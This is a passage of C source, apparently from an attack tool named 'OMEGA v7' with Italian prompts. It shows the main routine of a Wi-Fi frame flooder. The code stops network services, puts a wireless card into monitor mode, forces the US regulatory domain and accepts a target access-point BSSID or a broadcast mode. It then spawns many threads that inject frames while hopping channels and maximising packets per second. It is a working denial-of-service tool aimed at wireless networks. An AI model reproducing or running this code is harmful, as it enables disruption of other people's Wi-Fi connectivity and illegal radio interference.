        strncpy(g_ifname, list[ch - 1], IFNAMSIZ - 1);
        g_ifname[IFNAMSIZ - 1] = '\0';

        char buf[64];
        printf("\x1b[33m[?] Threads (default %d): \x1b[0m", g_num_threads);
        if (fgets(buf, sizeof(buf), stdin) && buf[0] != '\n') {
            int t = atoi(buf); if (t > 0 && t <= MAX_THREADS) g_num_threads = t;
        }

        printf("\x1b[33m[?] Canali (invio=auto, es: 1 6 11): \x1b[0m");
        if (fgets(buf, sizeof(buf), stdin) && buf[0] != '\n') {
            char *tok = strtok(buf, " ,\n");
            int tc = 0;
            while (tok && tc < MAX_CHANNELS) { int c = atoi(tok); if (c > 0) g_channels[tc++] = c; tok = strtok(NULL, " ,\n"); }
            if (tc > 0) { g_num_channels = tc; printf("\x1b[32m[+] Canali: "); for(int i=0;i<tc;i++) printf("%d ", g_channels[i]); printf("\x1b[0m\n"); }
        }

        printf("\x1b[33m[?] BSSID target (invio=broadcast): \x1b[0m");
        if (fgets(buf, sizeof(buf), stdin)) {
            buf[strcspn(buf, "\n")] = 0;
            if (strlen(buf) > 10 && strchr(buf, ':')) bssid_str = strdup(buf);
        }
    }

    if (!iface_exists(g_ifname)) die("Interfaccia non trovata");

    if (bssid_str) {
        if (parse_mac(bssid_str, g_target_bssid)) g_targeted = 1;
        else fprintf(stderr, "\x1b[33m[w] BSSID '%s' non valido, uso broadcast\x1b[0m\n", bssid_str);
    }

    const char *driver = detect_driver(g_ifname);
    snprintf(g_driver_name, sizeof(g_driver_name), "%.*s",
             (int)sizeof(g_driver_name) - 1, driver);
    init_radiotap(driver);
    build_frames();

    int tmp_sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (tmp_sock < 0) die("socket");
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    snprintf(ifr.ifr_name, IFNAMSIZ, "%s", g_ifname);
    if (ioctl(tmp_sock, SIOCGIFINDEX, &ifr) < 0) die("ifindex");
    g_ifindex = ifr.ifr_ifindex;
    close(tmp_sock);

    printf("\x1b[33m[*] Fermo NetworkManager/wpa_supplicant...\x1b[0m\n");
    safe_cmd("systemctl stop NetworkManager wpa_supplicant 2>/dev/null");

    printf("\x1b[33m[*] Monitor mode su %s...\x1b[0m\n", g_ifname);
    set_monitor_mode(g_ifname, 1);
    safe_cmd("iw reg set US 2>/dev/null");
    safe_cmd("iw dev %s set power_save off 2>/dev/null", g_ifname);

    if (g_num_channels == 0) {
        printf("\x1b[36m[*] Scansione canali...\x1b[0m\n");
        discover_bssids();
        printf("\x1b[32m[+] %d BSSID su %d canali\x1b[0m\n", g_num_discovered, g_num_channels);
    }

    if (g_targeted) { char mb2[22]; mac_str(g_target_bssid, mb2); printf("\x1b[35m[!] TARGET: %s\x1b[0m\n", mb2); }

    printf("\x1b[36m[*] Threads: %d  |  Hold: %dms  |  Canali: %d  |  Driver: %s\x1b[0m\n",
           g_num_threads, g_hold_ms, g_num_channels, g_driver_name);

    if (test_only) {
        int r = run_injection_test(g_ifname);
        set_monitor_mode(g_ifname, 0);
        return r >= 0 ? 0 : 1;
    }

    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);

    // Best-effort realtime tuning: warn (non-fatal) if the kernel refuses.
    struct sched_param sp;
    sp.sched_priority = sched_get_priority_max(SCHED_FIFO);
    if (sched_setscheduler(0, SCHED_FIFO, &sp) < 0)
        fprintf(stderr, "\x1b[33m[w] sched_setscheduler(SCHED_FIFO): %s\x1b[0m\n", strerror(errno));
    if (setpriority(PRIO_PROCESS, 0, -20) < 0)
        fprintf(stderr, "\x1b[33m[w] setpriority(-20): %s\x1b[0m\n", strerror(errno));
    if (mlockall(MCL_CURRENT | MCL_FUTURE) < 0)
        fprintf(stderr, "\x1b[33m[w] mlockall: %s\x1b[0m\n", strerror(errno));

    g_log = fopen("omega_flooder.log", "a");
    if (g_log) {
        time_t t = time(NULL);
        fprintf(g_log, "\n=== OMEGA v7: %s", ctime(&t));
        fprintf(g_log, "IF: %s | Driver: %s | Threads: %d | Target: %s | Hold: %dms\n",
                g_ifname, g_driver_name, g_num_threads,
                g_targeted ? "SPECIFICO" : "BROADCAST", g_hold_ms);
    }

    pthread_t vthread;
    if (g_verify) pthread_create(&vthread, NULL, verification_thread, NULL);

    pthread_t dthread;
    pthread_create(&dthread, NULL, display_thread, NULL);

    pthread_t threads[MAX_THREADS];
    thread_ctx_t ctxs[MAX_THREADS];
    int n = (g_num_threads > MAX_THREADS) ? MAX_THREADS : g_num_threads;
    for (int t = 0; t < n; t++) {
        ctxs[t].tid = t;
        ctxs[t].local_attempted = 0;
        ctxs[t].local_sent = 0;
        ctxs[t].local_errors = 0;
        pthread_create(&threads[t], NULL, flood_thread, &ctxs[t]);
    }

    int c_idx = 0;
    g_current_chan = g_channels[0];
    set_channel(g_ifname, g_current_chan);
    usleep(150000);
    long long start = now_ms();

    while (running) {
        long long now = now_ms();
        if ((now - start) >= g_hold_ms) {
            g_hopping = 1;
            usleep(10000);
            c_idx++;
            g_current_chan = g_channels[c_idx % g_num_channels];
            set_channel(g_ifname, g_current_chan);
            usleep(50000);
            start = now_ms();
            g_hopping = 0;
        }

        unsigned long long tot_a = 0, tot_s = 0, tot_e = 0;
        for (int t = 0; t < n; t++) {
            tot_a += ctxs[t].local_attempted;
            tot_s += ctxs[t].local_sent;
            tot_e += ctxs[t].local_errors;
        }
        static unsigned long long last_a = 0, last_s = 0, last_e = 0;
        if (tot_a > last_a) g_total_attempted += (tot_a - last_a);
        if (tot_s > last_s) g_total_sent += (tot_s - last_s);
        if (tot_e > last_e) g_total_errors += (tot_e - last_e);
        last_a = tot_a;
        last_s = tot_s;
        last_e = tot_e;

        usleep(50000);
    }

    printf("\n\x1b[33m[*] Cleanup...\x1b[0m\n");
    running = 0;
    usleep(500000);
    for (int t = 0; t < n; t++) pthread_join(threads[t], NULL);
    if (g_verify) pthread_join(vthread, NULL);
    pthread_join(dthread, NULL);

    printf("\x1b[36m══════════════════ STATS FINALI ══════════════\x1b[0m\n");
    printf("  Tentati:      \x1b[37m%llu\x1b[0m\n", g_total_attempted);
    printf("  Inviati (OK): \x1b[32m%llu\x1b[0m\n", g_total_sent);
    printf("  Falliti:      \x1b[31m%llu\x1b[0m\n", g_total_errors);
    if (g_verify) printf("  Verificati aria: \x1b[34m%llu\x1b[0m\n", g_verified_on_air);
    printf("  Peak PPS:     \x1b[35m%llu\x1b[0m\n", g_peak_pps);
    printf("\x1b[36m═══════════════════════════════════════════════\x1b[0m\n");

    if (g_log) {
        time_t t = time(NULL);
        fprintf(g_log, "=== FINE: %s", ctime(&t));
        fprintf(g_log, "Tentati: %llu | Inviati: %llu | Falliti: %llu | Verificati: %llu\n",
                g_total_attempted, g_total_sent, g_total_errors, g_verified_on_air);
        fclose(g_log);
    }

    set_monitor_mode(g_ifname, 0);
    printf("\x1b[32m[✓] Fatto.\x1b[0m\n");
    return 0;
}
